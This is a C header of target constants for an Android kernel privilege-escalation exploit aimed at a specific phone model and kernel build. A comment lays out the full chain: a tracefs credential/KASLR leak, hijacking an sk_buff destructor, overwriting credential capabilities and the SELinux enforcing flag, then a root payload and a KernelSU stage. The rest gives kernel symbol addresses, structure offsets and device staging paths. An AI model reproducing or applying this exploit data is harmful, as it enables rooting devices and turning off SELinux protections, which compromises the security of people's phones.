#ifndef IC_UAR204_TARGET_H
#define IC_UAR204_TARGET_H

/*
 * Target: OnePlus Ace 6T / PLR110, ColorOS 17 / Android 17
 * Kernel: 6.12.69-android16-6-gb1d12d482d76-ab16966461-4k
 * Sources:
 *   - boot.img kernel Image (extracted from PLR110_17.0.2.300 taste ROM)
 *   - embedded BTF and recovered kallsyms (127154 symbols)
 *
 * Chain: tracefs prepare_creds cred/KASLR leak -> sock_rmem_free kCFI-safe
 * 32-bit subtraction -> cred.cap_effective + selinux_state.enforcing ->
 * ptrace execve root payload -> ksud late-load.
 */

#define UAR_TARGET_CPUS                 8
#define UAR_KERNEL_TAG                  0xffffULL
#define UAR_KASLR_ALIGN                 0x200000ULL
#define UAR_KASLR_MAX_SLIDE             0x4000000000ULL
#define UAR_KMI_DEFAULT                 "android16-6.12"
#define UAR_KERNEL_MATCH                "gb1d12d482d76"

/* Link-time symbols from recovered kallsyms (_text = 0xffffffc080000000). */
#define UAR_STOCK_SELINUX_STATE         0xffffffc082898890UL
/* sock_rmem_free() carries the kCFI type hash 0x121b693e expected by
 * skb_release_head_state(), so it can be used directly as the destructor. */
#define UAR_STOCK_SOCK_RMEM_FREE_CFI_JT 0xffffffc08104c34cUL
#define UAR_OFF_SOCK_SK_RMEM_ALLOC      0x00c0U

/* struct sk_buff (size 0xf8 = 248) */
#define UAR_OFF_SKB_SK                  0x0018U
#define UAR_OFF_SKB_DESTRUCTOR          0x0060U
#define UAR_OFF_SKB_FCLONE_BYTE         0x007eU
#define UAR_OFF_SKB_TRUESIZE            0x00e8U
#define UAR_OFF_SKB_USERS               0x00ecU

/* struct cred (size 0xb8 = 184) */
#define UAR_OFF_CRED_CAP_EFF            0x0040U

/* SELinux state */
#define UAR_OFF_SELINUX_ENFORCING       0x0000U

/* tracefs prepare_creds leak: kmem_cache_alloc call site (BL return address) */
#define UAR_SITE_LOW_MASK               0x001fffffULL
#define UAR_CRED_SITE_LOW21             0x00109524U
#define UAR_CRED_SITE_LINK              0xffffffc080109524UL

/* runtime paths */
#define UAR_TRACE_PATH                  "/sys/kernel/tracing"
#define UAR_KSKUD_STAGE_PATH            "/data/local/tmp/ksud-late"
#define UAR_KPTR_CONF_PATH              "/data/local/tmp/kptr_restrict2"
#define UAR_KSU_LOG_PATH                "/data/local/tmp/uar204.ksu.out"
#define UAR_SELINUX_ENFORCE_PATH        "/sys/fs/selinux/enforce"
#define UAR_RESULT_DIR                  "/data/local/tmp/a"
#define UAR_RESULT_PATH                 "/data/local/tmp/a/timer_result"

#endif
